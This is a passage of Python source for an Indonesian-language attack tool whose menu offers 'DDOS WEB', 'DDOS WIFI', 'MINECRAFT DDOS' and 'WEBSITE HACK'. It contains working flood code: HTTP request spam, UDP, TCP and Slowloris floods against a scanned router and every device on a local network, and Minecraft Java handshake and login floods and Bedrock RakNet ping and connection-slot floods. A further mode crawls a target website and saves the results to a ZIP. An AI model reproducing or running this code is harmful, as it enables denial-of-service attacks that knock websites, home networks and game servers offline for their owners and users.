        hdr=(f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nConnection: keep-alive\r\n\r\n").encode()
        while not stop.is_set():
            try:
                s=socket.socket(); s.settimeout(2); s.connect((host,port))
                for _ in range(50): s.send(hdr)
                s.close()
            except Exception: pass
    funcs={"1":[_udp],"2":[_tcp],"3":[_http],"4":[_udp,_tcp,_http]}
    for fn in funcs.get(mode,[_http]):
        for _ in range(tc): threading.Thread(target=fn,args=(WEB_STOP,),daemon=True).start()
    print(f"{G}[+] Flood aktif. Ctrl+C untuk berhenti.{N}\n")
    try:
        sent=0
        while True:
            time.sleep(5); sent+=tc*5
            print(f"\r{R}[~] ~{sent:,} req terkirim | {tc} thread aktif{N}",end="",flush=True)
    except KeyboardInterrupt:
        WEB_STOP.set(); print(f"\n{G}[+] Dihentikan.{N}")
    input(f"\n{C}Enter untuk kembali...{N}")

def tui_ddos_wifi(stdscr):
    gw = ui_input("IP Gateway:", "192.168.1.1", "DDOS WIFI", stdscr)
    ui_endwin(); clear(); print_banner(); box_print("DDOS WIFI")
    WIFI_STOP=threading.Event()
    hosts=scan_jaringan(gw)
    if not hosts:
        print(f"{R}[!] Tidak ada device ditemukan.{N}")
        input(f"{C}Enter...{N}"); return
    tampilkan_hosts(hosts)
    target_opts=[h["ip"] for h in hosts]+["SEMUA — router + seluruh device","← Kembali"]
    t_idx=ui_menu("PILIH TARGET",target_opts)
    if t_idx is None or t_idx==len(target_opts)-1: return
    if t_idx==len(target_opts)-2:
        targets=[gw]+[h["ip"] for h in hosts]; label=f"ROUTER + {len(hosts)} device"
    else:
        targets=[hosts[t_idx]["ip"]]; label=targets[0]
    mode_opts=["UDP Multi-Port Flood","TCP Connection Flood","Slowloris (port 80)","Kombinasi semua","← Kembali"]
    m_idx=ui_menu("MODE SERANGAN",mode_opts,f"Target: {label}")
    if m_idx is None or m_idx==4: return
    mode=str(m_idx+1)
    tc_str=ui_input("Thread per target:","50","DDOS WIFI")
    tc=int(tc_str) if tc_str.isdigit() else 50
    clear(); print_banner()
    print(f"{G}[+] Target: {B}{label}{N} | Mode: {mode_opts[m_idx]} | Threads: {tc}\n")
    def launch(ip,tc):
        if mode=="1":
            for _ in range(tc): threading.Thread(target=udp_multiport,args=(ip,WIFI_STOP),daemon=True).start()
        elif mode=="2":
            for _ in range(tc): threading.Thread(target=tcp_flood,args=(ip,WIFI_STOP),daemon=True).start()
        elif mode=="3":
            threading.Thread(target=slowloris,args=(ip,80,WIFI_STOP),daemon=True).start()
        elif mode=="4":
            for _ in range(tc//2): threading.Thread(target=udp_multiport,args=(ip,WIFI_STOP),daemon=True).start()
            for _ in range(tc//2): threading.Thread(target=tcp_flood,args=(ip,WIFI_STOP),daemon=True).start()
            threading.Thread(target=slowloris,args=(ip,80,WIFI_STOP),daemon=True).start()
    for ip in targets: launch(ip,tc); print(f"{G}[+] Launched → {ip}{N}")
    print(f"\n{G}[+] Serangan aktif ke {label}. Ctrl+C untuk berhenti.{N}\n")
    try:
        while True: time.sleep(3)
    except KeyboardInterrupt:
        WIFI_STOP.set(); print(f"\n{G}[+] Dihentikan.{N}")
    input(f"\n{C}Enter untuk kembali...{N}")

# ── Minecraft attack primitives ───────────────────────────────────────────────

def _mc_java_handshake_flood(host, port, stop_event):
    """
    Java Edition — kirim Handshake packet (0x00) + Status Request (0x00) terus-menerus.
    Format: VarInt length | packet_id 0x00 | protocol_ver | host | port | next_state=1
    Server harus proses tiap handshake → CPU/thread exhaustion.
    """
    def _varint(n):
        buf = b""
        while True:
            part = n & 0x7F; n >>= 7
            buf += bytes([part | (0x80 if n else 0)]); 
            if not n: break
        return buf

    def _build_handshake(host, port):
        host_b   = host.encode("utf-8")
        payload  = (b"\x00"                      # packet id
                    + _varint(758)               # protocol version (1.18.x compat)
                    + _varint(len(host_b))
                    + host_b
                    + port.to_bytes(2, "big")
                    + _varint(1))                # next_state = status
        return _varint(len(payload)) + payload

    def _build_status_request():
        return b"\x01\x00"  # length=1, packet_id=0x00

    pkt = _build_handshake(host, port) + _build_status_request()
    while not stop_event.is_set():
        try:
            s = socket.socket(); s.settimeout(2)
            s.connect((host, port))
            s.sendall(pkt)
            s.close()
        except Exception:
            pass

def _mc_java_login_flood(host, port, stop_event):
    """
    Java Edition — kirim Handshake (next_state=2 / login) + Login Start packet.
    Server allocate login session per koneksi → memory + thread exhaustion.
    """
    def _varint(n):
        buf = b""
        while True:
            part = n & 0x7F; n >>= 7
            buf += bytes([part | (0x80 if n else 0)])
            if not n: break
        return buf

    def _build_handshake_login(host, port):
        host_b  = host.encode("utf-8")
        payload = (b"\x00"
                   + _varint(758)
                   + _varint(len(host_b))
                   + host_b
                   + port.to_bytes(2, "big")
                   + _varint(2))               # next_state = login
        return _varint(len(payload)) + payload

    def _build_login_start(name):
        name_b  = name.encode("utf-8")
        payload = b"\x00" + _varint(len(name_b)) + name_b
        return _varint(len(payload)) + payload

    names = [f"Bot{''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=6))}" for _ in range(50)]
    while not stop_event.is_set():
        try:
            s = socket.socket(); s.settimeout(2)
            s.connect((host, port))
            s.sendall(_build_handshake_login(host, port))
            s.sendall(_build_login_start(random.choice(names)))
            time.sleep(0.1)
            s.close()
        except Exception:
            pass

def _mc_java_tcp_flood(host, port, stop_event):
    """Java Edition — raw TCP connection flood, saturasi listener backlog."""
    while not stop_event.is_set():
        try:
            s = socket.socket(); s.settimeout(1)
            s.connect((host, port))
            s.send(os.urandom(random.randint(64, 1400)))
            s.close()
        except Exception:
            pass

def _mc_bedrock_udp_flood(host, port, stop_event):
    """
    Bedrock Edition — UDP flood dengan RakNet Unconnected Ping (0x01).
    Server proses tiap ping → CPU hit tanpa perlu handshake penuh.
    Magic bytes RakNet: 00 FF FF 00 FE FE FE FE FD FD FD FD 12 34 56 78
    """
    MAGIC = bytes([0x00,0xFF,0xFF,0x00,0xFE,0xFE,0xFE,0xFE,
                   0xFD,0xFD,0xFD,0xFD,0x12,0x34,0x56,0x78])
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while not stop_event.is_set():
        try:
            ts   = int(time.time() * 1000).to_bytes(8, "big")
            ping = b"\x01" + ts + MAGIC + os.urandom(8)   # ID + time + magic + client GUID
            s.sendto(ping, (host, port))
        except Exception:
            pass

def _mc_bedrock_open_connection_flood(host, port, stop_event):
    """
    Bedrock Edition — kirim Open Connection Request 1 (0x05) terus-menerus.
    Server allocate connection slot per request → slot exhaustion.
    """
    MAGIC = bytes([0x00,0xFF,0xFF,0x00,0xFE,0xFE,0xFE,0xFE,
                   0xFD,0xFD,0xFD,0xFD,0x12,0x34,0x56,0x78])
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while not stop_event.is_set():
        try:
            # 0x05 | MAGIC | RakNet protocol ver (10) | MTU padding
            req = b"\x05" + MAGIC + b"\x0a" + os.urandom(random.randint(400, 1400))
            s.sendto(req, (host, port))
        except Exception:
            pass

def _mc_bedrock_raw_udp(host, port, stop_event):
    """Bedrock Edition — raw UDP flood, saturasi bandwidth."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = os.urandom(1400)
    while not stop_event.is_set():
        try: s.sendto(payload, (host, port))
        except Exception: pass

# ── Handler Minecraft ─────────────────────────────────────────────────────────

def _mc_execute(host, port, edition, mode_idx, tc, stop_event):
    """Launch thread sesuai edition + mode."""
    if edition == "java":
        funcs = {
            0: _mc_java_handshake_flood,
            1: _mc_java_login_flood,
            2: _mc_java_tcp_flood,
            3: None,  # kombinasi
        }
        if mode_idx == 3:
            workers = [_mc_java_handshake_flood, _mc_java_login_flood, _mc_java_tcp_flood]
            for fn in workers:
                for _ in range(tc // 3 or 1):
                    threading.Thread(target=fn, args=(host, port, stop_event), daemon=True).start()
        else:
            fn = funcs.get(mode_idx, _mc_java_tcp_flood)
            for _ in range(tc):
                threading.Thread(target=fn, args=(host, port, stop_event), daemon=True).start()
    else:  # bedrock
        funcs = {
            0: _mc_bedrock_udp_flood,
            1: _mc_bedrock_open_connection_flood,
            2: _mc_bedrock_raw_udp,
            3: None,  # kombinasi
        }
        if mode_idx == 3:
            workers = [_mc_bedrock_udp_flood, _mc_bedrock_open_connection_flood, _mc_bedrock_raw_udp]
            for fn in workers:
                for _ in range(tc // 3 or 1):
                    threading.Thread(target=fn, args=(host, port, stop_event), daemon=True).start()
        else:
            fn = funcs.get(mode_idx, _mc_bedrock_raw_udp)
            for _ in range(tc):
                threading.Thread(target=fn, args=(host, port, stop_event), daemon=True).start()

def tui_ddos_game(stdscr):
    # ── Pilih edition dulu ────────────────────────────────────────────────────
    edition_opts = ["☕ Java Edition", "🪨 Bedrock Edition", "← Kembali"]
    e_idx = ui_menu("MINECRAFT DDOS", edition_opts, "Pilih edition server target", stdscr)
    if e_idx is None or e_idx == 2: return
    edition     = "java" if e_idx == 0 else "bedrock"
    edition_lbl = edition_opts[e_idx]
    default_port = "25565" if edition == "java" else "19132"
    section_lbl  = f"MINECRAFT — {edition_lbl}"

    # ── Input ─────────────────────────────────────────────────────────────────
    host   = ui_input("IP Server:", "", section_lbl, stdscr)
    if not host: return
    port_s = ui_input("Port Server:", default_port, section_lbl, stdscr)
    port   = int(port_s) if port_s.isdigit() else int(default_port)
    tc_s   = ui_input("Jumlah Thread:", "100", section_lbl, stdscr)
    tc     = int(tc_s) if tc_s.isdigit() else 100

    # ── Pilih mode DDoS ───────────────────────────────────────────────────────
    if edition == "java":
        mode_opts = [
            "Handshake Flood    — status request loop, CPU exhaustion",
            "Login Flood        — login session spam, memory + thread",
            "TCP Connection     — raw TCP flood, listener backlog",
            "Kombinasi semua    — 3 vektor sekaligus",
            "← Kembali",
        ]
    else:
        mode_opts = [
            "RakNet Ping Flood  — Unconnected Ping loop, CPU hit",
            "Open Conn Flood    — slot exhaustion via OpenReq1",
            "Raw UDP Flood      — bandwidth saturation",
            "Kombinasi semua    — 3 vektor sekaligus",
            "← Kembali",
        ]
    m_idx = ui_menu(f"MODE — {edition_lbl}", mode_opts, f"{host}:{port}", stdscr)
    if m_idx is None or m_idx == 4: return

    ui_endwin(); clear(); print_banner(); box_print(section_lbl)

    MC_STOP = threading.Event()
    proto_note = "TCP" if edition == "java" else "UDP"
    print(f"  {G}Edition : {C}{edition_lbl}{N}")
    print(f"  {G}Target  : {C}{host}:{port}{N}  ({proto_note})")
    print(f"  {G}Mode    : {C}{mode_opts[m_idx].split('—')[0].strip()}{N}")
    print(f"  {G}Threads : {C}{tc}{N}\n")

    _mc_execute(host, port, edition, m_idx, tc, MC_STOP)

    print(f"{G}[+] Flood aktif. Ctrl+C untuk berhenti.{N}\n")
    try:
        t0 = time.time()
        while True:
            time.sleep(3)
            elapsed = int(time.time() - t0)
            print(f"\r{R}[~] Running {elapsed}s | {tc} thread aktif{N}", end="", flush=True)
    except KeyboardInterrupt:
        MC_STOP.set(); print(f"\n{G}[+] Dihentikan.{N}")
    input(f"\n{C}Enter untuk kembali...{N}")

def tui_website_hack(stdscr):
    url = ui_input("URL Target (contoh: http://example.com):","","WEBSITE HACK",stdscr)
    if not url: return
    level_opts=["Lv.1 — HTML saja","Lv.2 — 320 path + crawl + AI","Lv.3 — 500 path + crawl + AI",
                "Lv.4 — 1000 path + crawl semua + AI","Lv.5 — 5000 path + crawl semua + AI","← Kembali"]
    l_idx=ui_menu("LEVEL CRAWL",level_opts,url,stdscr)
    if l_idx is None or l_idx==5: return
    level=str(l_idx+1)
    ui_endwin(); clear(); print_banner(); box_print("WEBSITE HACK")
    base_url=_normalize_url(url)
    print(f"{G}[*] Target : {base_url}{N}")
    print(f"{G}[*] Level  : {level_opts[l_idx]}{N}\n")
    zip_path,summary=run_website_hack(base_url,level,lambda t: print(f"  {C}{t}{N}"))
    print(f"\n"); box_print("HASIL"); print(summary)
    if zip_path and os.path.exists(zip_path):
        dest=_auto_save_zip(zip_path)
        print(f"\n{G}[+] ZIP tersimpan otomatis:{N}\n    {Y}{dest}{N}")
        try:
            if dest!=zip_path: os.remove(zip_path)
        except Exception: pass
    else:
        print(f"\n{R}[!] Tidak ada ZIP yang dihasilkan.{N}")
    input(f"\n{C}Enter untuk kembali...{N}")

# ══════════════════════════════════════════════════════════════════════════════
# MENU UTAMA
# ══════════════════════════════════════════════════════════════════════════════

def menu_utama():
    menu_items=[
        ("🌐 DDOS WEB",     tui_ddos_web),
        ("📡 DDOS WIFI",    tui_ddos_wifi),
        ("🎮 MINECRAFT DDOS", tui_ddos_game),
        ("🔍 WEBSITE HACK", tui_website_hack),
        ("EXIT",            None),
    ]
    labels=[item[0] for item in menu_items]
    while True:
        if _HAS_CURSES:
            idx = curses.wrapper(lambda s: curses_menu(
                s,"MENU UTAMA",labels,
                f"{get_realtime_clock()}  |  {_DEVICE_LABEL}"
            ))
        else:
            idx = plain_menu("MENU UTAMA",labels,
                             f"{get_realtime_clock()}  |  {_DEVICE_LABEL}")
        if idx is None or idx==len(labels)-1: sys.exit(0)
        _,handler=menu_items[idx]
        if handler: ui_wrap(handler)

if __name__=="__main__":
    try:
        menu_utama()
    except KeyboardInterrupt:
        print(f"\n{G}[+] Keluar.{N}"); sys.exit(0)
